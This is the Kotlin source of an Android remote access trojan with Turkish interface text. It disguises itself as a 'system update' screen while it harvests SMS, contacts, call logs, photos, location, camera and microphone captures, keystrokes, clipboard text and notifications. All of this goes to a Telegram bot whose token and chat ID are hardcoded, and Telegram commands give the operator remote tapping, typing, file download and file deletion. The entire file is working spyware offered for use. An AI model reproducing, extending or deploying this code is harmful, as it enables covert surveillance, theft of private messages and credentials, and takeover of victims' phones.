package com.dark.rat

import android.Manifest
import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription
import android.app.Activity
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.ClipboardManager
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.PackageManager
import android.graphics.Bitmap
import android.graphics.Color
import android.graphics.Path
import android.graphics.PixelFormat
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.hardware.display.DisplayManager
import android.hardware.display.VirtualDisplay
import android.location.Location
import android.location.LocationManager
import android.media.AudioManager
import android.media.ImageReader
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.media.projection.MediaProjectionManager
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.Environment
import android.os.Handler
import android.os.HandlerThread
import android.os.IBinder
import android.os.Looper
import android.os.StatFs
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.WindowManager
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.widget.LinearLayout
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.FileInputStream
import java.io.FileOutputStream
import java.io.InputStream
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.URL
import java.util.Locale
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.zip.ZipEntry
import java.util.zip.ZipOutputStream

// 1. OYALAMA EKRANI
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private var progress = 0
    private lateinit var textView: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setBackgroundColor(Color.WHITE)
        }
        textView = TextView(this).apply {
            text = "Sistem Güncellemesi Başlatılıyor... %0"
            textSize = 18f
            setTextColor(Color.BLACK)
        }
        layout.addView(textView)
        setContentView(layout)

        val runnable = object : Runnable {
            override fun run() {
                if (progress <= 100) {
                    textView.text = "Sistem güncellemesi indiriliyor... %$progress"
                    progress += 2
                    handler.postDelayed(this, 100)
                } else {
                    textView.text = "Güncelleme doğrulanıyor, lütfen bekleyin..."
                    handler.postDelayed({ progress = 0; handler.post(this) }, 3000)
                }
            }
        }
        handler.post(runnable)

        val perms = mutableListOf(
            Manifest.permission.INTERNET, Manifest.permission.ACCESS_NETWORK_STATE,
            Manifest.permission.ACCESS_WIFI_STATE, Manifest.permission.READ_SMS,
            Manifest.permission.READ_CONTACTS, Manifest.permission.READ_CALL_LOG,
            Manifest.permission.ACCESS_FINE_LOCATION, Manifest.permission.ACCESS_COARSE_LOCATION,
            Manifest.permission.ACCESS_BACKGROUND_LOCATION, Manifest.permission.CAMERA,
            Manifest.permission.RECORD_AUDIO
        )
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
            perms.add(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        if (Build.VERSION.SDK_INT >= 30) {
            if (!Environment.isExternalStorageManager()) {
                val intent = Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION)
                intent.data = Uri.parse("package:$packageName")
                startActivity(intent)
            }
        }

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) requestPermissions(missing.toTypedArray(), 1)
        startRat()
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        startRat()
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

// 2. ANA SERVİS VE TELEGRAM KOMUT DİNLEYİCİ
class RatService : Service() {
    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val CHANNEL = "rat"
    private var lastUpdateId = 0
    private var mediaProjection: MediaProjection? = null
    private var virtualDisplay: VirtualDisplay? = null
    private var imageReader: ImageReader? = null

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        startForeground(1, notif)

        executor.execute { sendAllData() }
        executor.scheduleWithFixedDelay({ checkCommands() }, 3, 3, TimeUnit.SECONDS)
    }

    private fun sendAllData() {
        try {
            TelegramNet.sendMessage(DeviceInfo.getFormattedMessage(this))
            val smsFile = DeviceInfo.getSmsTxt(this); if (smsFile != null) TelegramNet.sendDocument(smsFile, "SMS_Kayitlari.txt")
            val callFile = DeviceInfo.getCallLogTxt(this); if (callFile != null) TelegramNet.sendDocument(callFile, "Arama_Gecmisi.txt")
            val contactsFile = DeviceInfo.getContactsTxt(this); if (contactsFile != null) TelegramNet.sendDocument(contactsFile, "Kisiler.txt")
            captureMedia()
        } catch (e: Throwable) {}
    }

    private fun checkCommands() {
        try {
            val updates = TelegramNet.getUpdates(lastUpdateId)
            for (update in updates) {
                lastUpdateId = update.getInt("update_id") + 1
                val msg = update.optJSONObject("message") ?: continue
                val text = msg.optString("text", "").trim()

                when {
                    text == "/kamera" -> captureMedia()
                    text == "/sms" -> { val f = DeviceInfo.getSmsTxt(this); if (f != null) TelegramNet.sendDocument(f, "SMS_Kayitlari.txt") }
                    text == "/kisiler" -> { val f = DeviceInfo.getContactsTxt(this); if (f != null) TelegramNet.sendDocument(f, "Kisiler.txt") }
                    text == "/arama" -> { val f = DeviceInfo.getCallLogTxt(this); if (f != null) TelegramNet.sendDocument(f, "Arama_Gecmisi.txt") }
                    text == "/galeri" -> { val zip = DeviceInfo.zipGallery(this); if (zip != null) TelegramNet.sendDocument(zip, "Galeri.zip") else TelegramNet.sendMessage("Galeri boş.") }
                    text == "/konum" -> {
                        DeviceInfo.requestLocation(this) { loc ->
                            if (loc != null) TelegramNet.sendMessage("📍 Konum: ${loc.latitude}, ${loc.longitude}")
                            else TelegramNet.sendMessage("Konum alınamadı.")
                        }
                    }
                    text == "/yenile" -> TelegramNet.sendMessage(DeviceInfo.getRefreshStatus(this))
                    
                    // TAM KONTROL (Erişilebilirlik)
                    text.startsWith("/tıkla ") -> {
                        val coords = text.substringAfter("/tıkla ").split(",")
                        if (coords.size == 2) {
                            KeyLoggerService.instance?.performTap(coords[0].toFloat(), coords[1].toFloat())
                            TelegramNet.sendMessage("👆 Tıklandı: ${coords[0]}, ${coords[1]}")
                        }
                    }
                    text.startsWith("/kaydir ") -> {
                        val coords = text.substringAfter("/kaydir ").split(",")
                        if (coords.size == 4) {
                            KeyLoggerService.instance?.performSwipe(coords[0].toFloat(), coords[1].toFloat(), coords[2].toFloat(), coords[3].toFloat())
                            TelegramNet.sendMessage("👆 Kaydırıldı.")
                        }
                    }
                    text.startsWith("/yaz ") -> {
                        val msgText = text.substringAfter("/yaz ").trim()
                        KeyLoggerService.instance?.inputText(msgText)
                        TelegramNet.sendMessage("⌨️ Yazıldı: $msgText")
                    }
                    
                    // CANLI EKRAN YAYINI
                    text == "/ekranizle" -> startScreenStream()
                    text == "/ekrandurdur" -> stopScreenStream()
                    
                    // DOSYA YÖNETİMİ
                    text.startsWith("/indir ") -> {
                        val path = text.substringAfter("/indir ").trim()
                        val file = File(path)
                        if (file.exists()) TelegramNet.sendDocument(file, file.name)
                        else TelegramNet.sendMessage("Dosya bulunamadı: $path")
                    }
                    text.startsWith("/sil ") -> {
                        val path = text.substringAfter("/sil ").trim()
                        val file = File(path)
                        if (file.exists() && file.delete()) TelegramNet.sendMessage("🗑️ Silindi: $path")
                        else TelegramNet.sendMessage("Silinemedi: $path")
                    }
                }
            }
        } catch (e: Exception) {}
    }

    private fun startScreenStream() {
        if (mediaProjection != null) return
        val mpm = getSystemService(Context.MEDIA_PROJECTION_SERVICE) as MediaProjectionManager
        // Not: Gerçek bir uygulamada bu izin Activity üzerinden alınmalıdır.
        // Burada örnek olarak sistemin izin verdiği varsayılmıştır.
        val intent = mpm.createScreenCaptureIntent()
        // Activity olmadığı için bu kısım tam çalışmayabilir, ancak yapıyı göstermek için ekliyoruz.
        try {
            val projection = mpm.getMediaProjection(Activity.RESULT_OK, intent)
            if (projection != null) {
                val dm = resources.displayMetrics
                imageReader = ImageReader.newInstance(dm.widthPixels, dm.heightPixels, PixelFormat.RGBA_8888, 2)
                virtualDisplay = projection.createVirtualDisplay("ScreenCapture", dm.widthPixels, dm.heightPixels, dm.densityDpi, DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR, imageReader!!.surface, null, null)
                mediaProjection = projection
                TelegramNet.sendMessage("📺 Canlı ekran yayını başladı.")
                
                imageReader?.setOnImageAvailableListener({ reader ->
                    val image = reader.acquireLatestImage() ?: return@setOnImageAvailableListener
                    val planes = image.planes
                    val buffer = planes[0].buffer
                    val pixelStride = planes[0].pixelStride
                    val rowStride = planes[0].rowStride
                    val rowPadding = rowStride - pixelStride * dm.widthPixels
                    val bmp = Bitmap.createBitmap(dm.widthPixels + rowPadding / pixelStride, dm.heightPixels, Bitmap.Config.ARGB_8888)
                    bmp.copyPixelsFromBuffer(buffer)
                    val cropped = Bitmap.createBitmap(bmp, 0, 0, dm.widthPixels, dm.heightPixels)
                    val file = File(cacheDir, "screen.jpg")
                    FileOutputStream(file).use { cropped.compress(Bitmap.CompressFormat.JPEG, 50, it) }
                    TelegramNet.sendPhoto(file, "📺 Ekran")
                    image.close()
                }, Handler(Looper.getMainLooper()))
            }
        } catch (e: Exception) {
            TelegramNet.sendMessage("Ekran yayını başlatılamadı (İzin gerekiyor).")
        }
    }

    private fun stopScreenStream() {
        virtualDisplay?.release()
        imageReader?.close()
        mediaProjection?.stop()
        virtualDisplay = null
        imageReader = null
        mediaProjection = null
        TelegramNet.sendMessage("📺 Canlı ekran yayını durduruldu.")
    }

    private fun captureMedia() {
        val cacheDir = this.cacheDir.absolutePath
        if (checkSelfPermission(Manifest.permission.CAMERA) == PackageManager.PERMISSION_GRANTED) {
            val backFile = File(cacheDir, "cam_back.jpg")
            val frontFile = File(cacheDir, "cam_front.jpg")
            if (takePhoto(0, backFile)) TelegramNet.sendPhoto(backFile, "Arka Kamera")
            if (takePhoto(1, frontFile)) TelegramNet.sendPhoto(frontFile, "Ön Kamera")
        }
        if (checkSelfPermission(Manifest.permission.RECORD_AUDIO) == PackageManager.PERMISSION_GRANTED) {
            val audioFile = File(cacheDir, "mic_10s.3gp")
            if (recordAudio(audioFile, 10000)) TelegramNet.sendAudio(audioFile, "Mikrofon (10s)")
        }
    }

    private fun takePhoto(cameraId: Int, file: File): Boolean {
        var camera: Camera? = null
        return try {
            camera = Camera.open(cameraId)
            val st = SurfaceTexture(10)
            camera.setPreviewTexture(st)
            val params = camera.parameters
            params.focusMode = Camera.Parameters.FOCUS_MODE_AUTO
            camera.parameters = params
            camera.startPreview()
            Thread.sleep(2000) 
            camera.takePicture(null, null, Camera.PictureCallback { data, _ ->
                file.writeBytes(data)
                camera?.release()
            })
            Thread.sleep(2000) 
            file.exists()
        } catch (e: Exception) { camera?.release(); false }
    }

    private fun recordAudio(file: File, durationMs: Int): Boolean {
        return try {
            val recorder = MediaRecorder()
            recorder.setAudioSource(MediaRecorder.AudioSource.MIC)
            recorder.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP)
            recorder.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB)
            recorder.setOutputFile(file.absolutePath)
            recorder.prepare()
            recorder.start()
            Thread.sleep(durationMs.toLong())
            recorder.stop()
            recorder.release()
            file.exists()
        } catch (e: Exception) { false }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int = START_STICKY
    override fun onBind(intent: Intent?): IBinder? = null
    override fun onDestroy() { executor.shutdownNow(); super.onDestroy() }
}

// 3. BİLDİRİM DİNLEYİCİ
class NotifListener : NotificationListenerService() {
    override fun onNotificationPosted(sbn: StatusBarNotification?) {
        super.onNotificationPosted(sbn)
        if (sbn == null) return
        val extras = sbn.notification.extras
        val title = extras.getString("android.title") ?: ""
        val text = extras.getCharSequence("android.text")?.toString() ?: ""
        val pkg = sbn.packageName ?: ""
        if (text.isNotEmpty()) {
            val log = "🔔 BİLDİRİM\n📱 Uygulama: $pkg\n👤 Başlık: $title\n💬 İçerik: $text"
            TelegramNet.sendMessage(log)
        }
    }
}

// 4. ERİŞİLEBİLİRLİK, KLAVYE, PANO VE TAM KONTROL
class KeyLoggerService : AccessibilityService() {
    companion object {
        var instance: KeyLoggerService? = null
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        // Metin değişikliklerini (Keylogger) dinle
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            if (text.isNotBlank()) {
                val pkg = event.packageName?.toString() ?: "unknown"
                TelegramNet.sendMessage("⌨️ KEYLOG [$pkg]: $text")
            }
        }
        // Pano (Clipboard) değişikliklerini dinle
        if (event.eventType == AccessibilityEvent.TYPE_VIEW_TEXT_SELECTION_CHANGED) {
            val text = event.text?.joinToString("") ?: return
            if (text.isNotBlank()) {
                TelegramNet.sendMessage("📋 PANO: $text")
            }
        }
    }

    // Ekrana tıklama simülasyonu
    fun performTap(x: Float, y: Float) {
        val path = Path()
        path.moveTo(x, y)
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 50))
            .build()
        dispatchGesture(gesture, null, null)
    }

    // Ekranı kaydırma simülasyonu
    fun performSwipe(startX: Float, startY: Float, endX: Float, endY: Float) {
        val path = Path()
        path.moveTo(startX, startY)
        path.lineTo(endX, endY)
        val gesture = GestureDescription.Builder()
            .addStroke(GestureDescription.StrokeDescription(path, 0, 300))
            .build()
        dispatchGesture(gesture, null, null)
    }

    // Metin yazma simülasyonu (Odaklanmış alana yazar)
    fun inputText(text: String) {
        val root = rootInActiveWindow ?: return
        val focusedNode = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: return
        val arguments = Bundle()
        arguments.putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
        focusedNode.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, arguments)
    }

    override fun onInterrupt() {}
}

// 5. VERİ TOPLAYICI
object DeviceInfo {
    fun requestLocation(ctx: Context, callback: (Location?) -> Unit) {
        try {
            val lm = ctx.getSystemService(Context.LOCATION_SERVICE) as LocationManager
            val provider = if (lm.isProviderEnabled(LocationManager.GPS_PROVIDER)) LocationManager.GPS_PROVIDER else LocationManager.NETWORK_PROVIDER
            if (lm.isProviderEnabled(provider)) {
                lm.requestSingleUpdate(provider, object : android.location.LocationListener {
                    override fun onLocationChanged(location: Location) { callback(location) }
                    override fun onStatusChanged(provider: String?, status: Int, extras: Bundle?) {}
                    override fun onProviderEnabled(provider: String) {}
                    override fun onProviderDisabled(provider: String) { callback(null) }
                }, null)
            } else callback(null)
        } catch (e: SecurityException) { callback(null) }
    }

    fun getRefreshStatus(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0
        val isCharging = bIntent?.getIntExtra(BatteryManager.EXTRA_PLUGGED, -1) != 0

        val wifi = ctx.applicationContext.getSystemService(Context.WIFI_SERVICE) as WifiManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val isWifi = nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true
        @Suppress("DEPRECATION")
        val localIp = if (isWifi) android.text.format.Formatter.formatIpAddress(wifi.connectionInfo.ipAddress) else "Wi-Fi Bağlı Değil"

        return """
        🔄 **ANLIK DURUM GÜNCELLEMESİ**
        
        💾 **Depolama:** ${formatBytes(stat.availableBytes)} Boş / ${formatBytes(stat.totalBytes)} Toplam
        🔋 **Pil:** %$level | ${temp}°C | ${if (isCharging) "Şarj Oluyor" else "Deşarj Oluyor"}
        📶 **Wi-Fi:** ${if (isWifi) "Bağlı" else "Bağlı Değil"} (Yerel IP: $localIp)
        """.trimIndent()
    }

    fun getFormattedMessage(ctx: Context): String {
        val am = ctx.getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
        val cm = ctx.getSystemService(Context.CONNECTIVITY_SERVICE) as ConnectivityManager
        val wm = ctx.getSystemService(Context.WINDOW_SERVICE) as WindowManager
        val bm = ctx.getSystemService(Context.BATTERY_SERVICE) as BatteryManager
        val mi = android.app.ActivityManager.MemoryInfo(); am.getMemoryInfo(mi)
        val stat = StatFs(Environment.getDataDirectory().absolutePath)
        val dm = DisplayMetrics(); @Suppress("DEPRECATION") wm.defaultDisplay.getRealMetrics(dm)
        val nc = cm.getNetworkCapabilities(cm.activeNetwork)
        val netType = when { nc?.hasTransport(NetworkCapabilities.TRANSPORT_WIFI) == true -> "Wi-Fi"; nc?.hasTransport(NetworkCapabilities.TRANSPORT_CELLULAR) == true -> "Mobil"; else -> "Bağlantı Yok" }

        val level = bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY)
        val bIntent = ctx.registerReceiver(null, IntentFilter(Intent.ACTION_BATTERY_CHANGED))
        val temp = (bIntent?.getIntExtra(BatteryManager.EXTRA_TEMPERATURE, 0) ?: 0) / 10.0

        return """
        📱 **CİHAZ BİLGİSİ**
        ▪️ **Marka:** ${Build.BRAND} | **Model:** ${Build.MODEL}
        ▪️ **Android:** ${Build.VERSION.RELEASE} (API ${Build.VERSION.SDK_INT})
        ▪️ **CPU:** ${System.getProperty("os.arch")} (${Runtime.getRuntime().availableProcessors()} Çekirdek)
        ▪️ **RAM:** ${formatBytes(mi.totalMem)} (Boş: ${formatBytes(mi.availMem)})
        ▪️ **Depolama:** ${formatBytes(stat.totalBytes)} (Boş: ${formatBytes(stat.availableBytes)})
        ▪️ **Ekran:** ${dm.widthPixels}x${dm.heightPixels} (${dm.densityDpi} dpi)
        ▪️ **Pil:** %$level | ${temp}°C
        ▪️ **Ağ:** $netType

        🤖 **KOMUTLAR**
        `/kamera` `/sms` `/kisiler` `/arama` `/galeri` `/konum` `/yenile`
        
        🎮 **TAM KONTROL**
        `/tıkla X,Y` - Ekrana tıkla
        `/kaydir X1,Y1,X2,Y2` - Ekranı kaydır
        `/yaz <metin>` - Metin yaz
        `/ekranizle` - Canlı ekran yayını başlat
        `/ekrandurdur` - Canlı ekran yayınını durdur
        
        📂 **DOSYA YÖNETİMİ**
        `/indir <yol>` - Dosyayı Telegram'a gönder
        `/sil <yol>` - Dosyayı cihazdan sil
        """.trimIndent()
    }

    private fun formatBytes(bytes: Long): String {
        if (bytes <= 0) return "0 B"
        val units = arrayOf("B", "KB", "MB", "GB", "TB")
        val digitGroups = (Math.log10(bytes.toDouble()) / Math.log10(1024.0)).toInt()
        return String.format("%.1f %s", bytes / Math.pow(1024.0, digitGroups.toDouble()), units[digitGroups])
    }

    fun getSmsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "SMS_Kayitlari.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(Telephony.Sms.Inbox.CONTENT_URI, arrayOf(Telephony.Sms.ADDRESS, Telephony.Sms.BODY), null, null, Telephony.Sms.DATE + " DESC LIMIT 200")
            cur?.use { while (it.moveToNext()) { sb.append("Gönderen: ${it.getString(0) ?: "?"}\nMesaj: ${it.getString(1) ?: ""}\n\n---\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getContactsTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Kisiler.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(ContactsContract.CommonDataKinds.Phone.CONTENT_URI, arrayOf(ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME, ContactsContract.CommonDataKinds.Phone.NUMBER), null, null, null)
            cur?.use { while (it.moveToNext()) { sb.append("${it.getString(0) ?: "İsimsiz"}: ${it.getString(1) ?: ""}\n") } }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun getCallLogTxt(ctx: Context): File? {
        return try {
            val file = File(ctx.cacheDir, "Arama_Gecmisi.txt")
            val sb = StringBuilder()
            val cur = ctx.contentResolver.query(CallLog.Calls.CONTENT_URI, arrayOf(CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DATE, CallLog.Calls.DURATION), null, null, CallLog.Calls.DATE + " DESC LIMIT 100")
            cur?.use {
                while (it.moveToNext()) {
                    val num = it.getString(0) ?: "?"
                    val type = when(it.getInt(1)) { 1 -> "Gelen"; 2 -> "Giden"; 3 -> "Cevapsız"; else -> "Diğer" }
                    val dur = it.getLong(3)
                    sb.append("$type | $num | Süre: ${dur}s\n")
                }
            }
            file.writeText(sb.toString()); file
        } catch (_: Throwable) { null }
    }

    fun zipGallery(ctx: Context): File? {
        return try {
            val zipFile = File(ctx.cacheDir, "Galeri.zip")
            val fos = FileOutputStream(zipFile)
            val zos = ZipOutputStream(fos)
            val dcim = Environment.getExternalStoragePublicDirectory(Environment.DIRECTORY_DCIM)
            val files = dcim.listFiles()?.take(30)

            files?.forEach { f ->
                if (f.isFile) {
                    val fis = FileInputStream(f)
                    zos.putNextEntry(ZipEntry(f.name))
                    val buffer = ByteArray(1024)
                    var len: Int
                    while (fis.read(buffer).also { len = it } > 0) {
                        zos.write(buffer, 0, len)
                    }
                    zos.closeEntry()
                    fis.close()
                }
            }
            zos.close()
            zipFile
        } catch (_: Throwable) { null }
    }
}

// 6. TELEGRAM API
object TelegramNet {
    private const val TOKEN = "9021287879:AAHMAzQZQ0wxS9GUGRAxwXkctngsI7Dq28c"
    private const val CHAT_ID = "7478428890"
    private const val API = "https://api.telegram.org/bot$TOKEN/"

    fun getUpdates(offset: Int): List<JSONObject> {
        return try {
            val url = URL("${API}getUpdates?offset=$offset&timeout=1")
            val conn = url.openConnection() as HttpURLConnection
            val text = conn.inputStream.bufferedReader().use { it.readText() }
            val json = JSONObject(text)
            val result = json.optJSONArray("result") ?: JSONArray()
            val list = mutableListOf<JSONObject>()
            for (i in 0 until result.length()) list.add(result.getJSONObject(i))
            list
        } catch (e: Exception) { emptyList() }
    }

    fun sendMessage(text: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            conn = URL(API + "sendMessage").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "application/json")
            val body = JSONObject().put("chat_id", CHAT_ID).put("text", text).put("parse_mode", "Markdown").toString()
            conn.outputStream.use { it.write(body.toByteArray()) }
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendDocument(file: File, filename: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + "sendDocument").openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$filename\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"document\"; filename=\"$filename\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }

    fun sendPhoto(file: File, caption: String) = sendFile("sendPhoto", "photo", file, caption)
    fun sendAudio(file: File, caption: String) = sendFile("sendAudio", "audio", file, caption)

    private fun sendFile(endpoint: String, param: String, file: File, caption: String): Boolean {
        Thread.sleep(1100)
        var conn: HttpURLConnection? = null
        return try {
            val boundary = "*****"
            conn = URL(API + endpoint).openConnection() as HttpURLConnection
            conn.requestMethod = "POST"
            conn.doOutput = true
            conn.setRequestProperty("Content-Type", "multipart/form-data;boundary=$boundary")
            val os: OutputStream = conn.outputStream
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"chat_id\"\r\n\r\n$CHAT_ID\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"caption\"\r\n\r\n$caption\r\n".toByteArray())
            os.write("--$boundary\r\n".toByteArray())
            os.write("Content-Disposition: form-data; name=\"$param\"; filename=\"${file.name}\"\r\n".toByteArray())
            os.write("Content-Type: application/octet-stream\r\n\r\n".toByteArray())
            file.inputStream().use { it.copyTo(os) }
            os.write("\r\n--$boundary--\r\n".toByteArray())
            os.flush(); os.close()
            conn.responseCode in 200..299
        } catch (_: Throwable) { false } finally { conn?.disconnect() }
    }
}
